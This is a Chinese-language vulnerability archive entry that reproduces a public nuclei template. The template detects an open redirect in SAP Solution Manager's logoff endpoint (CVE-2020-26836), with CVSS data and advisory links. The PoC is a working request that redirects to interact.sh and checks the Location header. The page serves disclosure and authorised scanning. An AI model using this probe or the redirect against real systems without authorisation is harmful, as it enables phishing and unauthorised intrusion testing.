---
title: 'sap-redirect: SAP Solution Manager - Open Redirect'
cve: ''
severity: 中危
type: ''
vendor: sap
product: SAP Solution Manager
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/sap-redirect.yaml
biupoc_url: https://poc.biu.life/ti/NBjG8kOhTZxmO-44tMtG4vCakmpw5t0tLJe9M7i5mVKaTAvwrCZQRIa_qHhPqmbyLTzCLQ7x3QuIcnbAgUvjs6dZT-nQ
references:
- https://nvd.nist.gov/vuln/detail/CVE-2020-26836
- https://onapsis.com/security-advisories/sap-solution-manager-open-redirect-trace-analysis/
- https://pentest-tools.com/vulnerabilities-exploits/sap-solution-manager-open-redirect_28267
- https://userapps.support.sap.com/sap/support/knowledge/en/3733767
- https://github.com/Onapsis/vulnerability_advisories/blob/main/2021/CVE-2020-26836/ONAPSIS-2021-0005-SAP_Solution_Manager_Open_Redirect_from_Trace_Analysis.md
- https://cloud.securitybridge.com/advisory/detail/2938650
- http://packetstormsecurity.com/files/163136/SAP-Solution-Manager-7.2-ST-720-Open-Redirection.html
- https://seclists.org/fulldisclosure/2021/Jun/25
- https://userapps.support.sap.com/sap/support/knowledge/en/3731280
- https://www.cybersecurity-help.cz/vdb/SB2020120811
---

# sap-redirect: SAP Solution Manager - Open Redirect

> 数据来源：[BiuPoC](https://poc.biu.life/ti/NBjG8kOhTZxmO-44tMtG4vCakmpw5t0tLJe9M7i5mVKaTAvwrCZQRIa_qHhPqmbyLTzCLQ7x3QuIcnbAgUvjs6dZT-nQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：SAP Solution Manager
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

SAP Solution Manager contains an open redirect vulnerability via the logoff endpoint. An attacker can redirect a user to a malicious site and possibly obtain sensitive information, modify data, and/or execute unauthorized operations.

## PoC

```yaml
id: sap-redirect

info:
  name: SAP Solution Manager - Open Redirect
  author: Gal Nagli
  severity: medium
  description: SAP Solution Manager contains an open redirect vulnerability via the logoff endpoint. An attacker can redirect a user to a malicious site and possibly obtain sensitive information, modify data, and/or execute unauthorized operations.
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N
    cvss-score: 6.1
    cwe-id: CWE-601
  metadata:
    max-request: 1
  tags: redirect,sap,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/sap/public/bc/icf/logoff?redirecturl=https://interact.sh"

    matchers-condition: and
    matchers:
      - type: status
        status:
          - 302
          - 301
          - 307

      - type: word
        words:
          - "Location: https://www.interact.sh"
          - "Location: https://interact.sh"
        condition: or
        part: header
# digest: 490a0046304402207faab1ee39a04cd5f25a528b751a071c5da39041779d1b4de4cdf96bd7d48f1502206702f6e4296ae59e165880484050c1317d1f0265ffa5697f1a0e0247c435602f:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_sap-redirect-sap-solution-manager-open-redirect.yaml`](../../pocs/2025/2025_sap-redirect-sap-solution-manager-open-redirect.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/sap-redirect.yaml
- https://nvd.nist.gov/vuln/detail/CVE-2020-26836
- https://onapsis.com/security-advisories/sap-solution-manager-open-redirect-trace-analysis/
- https://pentest-tools.com/vulnerabilities-exploits/sap-solution-manager-open-redirect_28267
- https://userapps.support.sap.com/sap/support/knowledge/en/3733767
- https://github.com/Onapsis/vulnerability_advisories/blob/main/2021/CVE-2020-26836/ONAPSIS-2021-0005-SAP_Solution_Manager_Open_Redirect_from_Trace_Analysis.md
- https://cloud.securitybridge.com/advisory/detail/2938650
- http://packetstormsecurity.com/files/163136/SAP-Solution-Manager-7.2-ST-720-Open-Redirection.html
- https://seclists.org/fulldisclosure/2021/Jun/25
- https://userapps.support.sap.com/sap/support/knowledge/en/3731280
- https://www.cybersecurity-help.cz/vdb/SB2020120811
